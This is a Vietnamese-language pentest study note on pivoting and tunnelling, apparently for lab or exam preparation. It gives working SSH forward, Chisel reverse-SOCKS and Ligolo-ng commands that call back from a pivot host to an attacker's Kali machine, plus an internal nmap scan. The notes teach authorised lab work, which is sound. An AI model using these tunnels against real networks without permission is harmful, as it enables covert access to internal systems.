# 07 · Pivot & tunneling — vẽ đường đi trước khi gõ lệnh

[Mục lục](../README.md) · [Quy ước](../README.md#quy-ước)

```txt
Kali ── đường kết nối đã có ── Pivot ── mạng nội bộ ── Internal target
                                   └─ localhost service
```

| Nhu cầu | Cách chọn | Hiểu đúng |
| --- | --- | --- |
| Một dịch vụ mà Pivot truy cập được | SSH local forward | Cổng local Kali chuyển tới đích nhìn từ Pivot |
| Nhiều kết nối TCP qua Pivot | SSH SOCKS hoặc Chisel reverse SOCKS | Ứng dụng cần dùng proxy phù hợp |
| Làm việc với subnet qua TUN | Ligolo-ng | Route phải đi đúng interface/session |
| Callback từ máy phía trong | Forward/listener cho chiều về | Tunnel truy cập vào không tự giải quyết callback |
| Double pivot | Ghép hai đoạn đã kiểm chứng riêng | Ghi rõ listener, session, subnet và interface từng đoạn |

## SSH · một service hoặc SOCKS

Chạy trên Kali, với tài khoản SSH hợp lệ trên Pivot:

```bash
# Kali:15432 → dịch vụ 127.0.0.1:5432 nhìn từ Pivot
ssh -N -L 127.0.0.1:15432:127.0.0.1:5432 LAB_USER@PIVOT

# SOCKS5 trên Kali:1080; kết nối thoát qua Pivot
ssh -N -D 127.0.0.1:1080 LAB_USER@PIVOT
```

Kiểm tra bằng client của dịch vụ hoặc ứng dụng có cấu hình SOCKS. Proxy TCP không tự mang theo raw SYN scan, ICMP hay mọi dạng UDP. [OpenSSH · ssh(1)](https://man.openbsd.org/ssh)

## Chisel · reverse SOCKS

Kali:

```bash
chisel server --port 9001 --reverse
```

Pivot — dùng fingerprint server hiển thị:

```bash
chisel client --fingerprint '<SERVER_FINGERPRINT>'   <KALI_IP>:9001 R:socks
```

SOCKS nằm trên máy chạy **server**, còn kết nối tới mạng nội bộ thoát từ **client** ở Pivot. Chỉ mở listener trong phạm vi mạng lab phù hợp; cấu hình auth theo hướng dẫn nếu nhiều client/máy có thể kết nối. [Chisel · README](https://github.com/jpillora/chisel)

## Ligolo-ng · TUN và một subnet

Kali — tạo interface và khởi động proxy:

```bash
sudo ip tuntap add user "$(whoami)" mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert
```

Trong console proxy: chạy `certificate_fingerprint`. Trên Pivot:

```bash
./agent -connect <KALI_IP>:11601 -accept-fingerprint <FINGERPRINT>
```

Trong console proxy: `session` → chọn đúng agent → `tunnel_start --tun ligolo`. Trên Kali thêm đúng mạng phía trong, ví dụ:

```bash
sudo ip route add <INTERNAL_CIDR> dev ligolo

# Kiểm tra TCP qua tunnel; thay port bằng dịch vụ dự kiến
nmap -sT -Pn -n --unprivileged -p 445,5985 <INTERNAL_IP>
```

Cú pháp console có thể khác giữa phiên bản; tài liệu hiện tại dùng `tunnel_start`, trong ghi chú cũ có `start`. Kiểm tra help của binary đang dùng. [Ligolo · Quickstart](https://docs.ligolo.ng/Quickstart/), [giới hạn scan](https://docs.ligolo.ng/)

**Checklist khi tunnel lỗi:** Pivot đi tới đích được chưa → kết nối agent/proxy sống chưa → đúng session/interface chưa → route đè VPN hay subnet khác không → DNS giải được tên nội bộ không → callback chiều về đã có chưa. Không xóa interface VPN `tun0` để “sửa nhanh”.

Nguồn nền: [Module 8 · Tunneling](https://app.notion.com/p/86a2c47221b4410a9203581db348d822), Flow · ToolBox và Resource · Tunneling.

---

[← 06 · Windows privilege escalation](06-windows-privesc.md) · [08 · Active Directory →](08-active-directory.md)
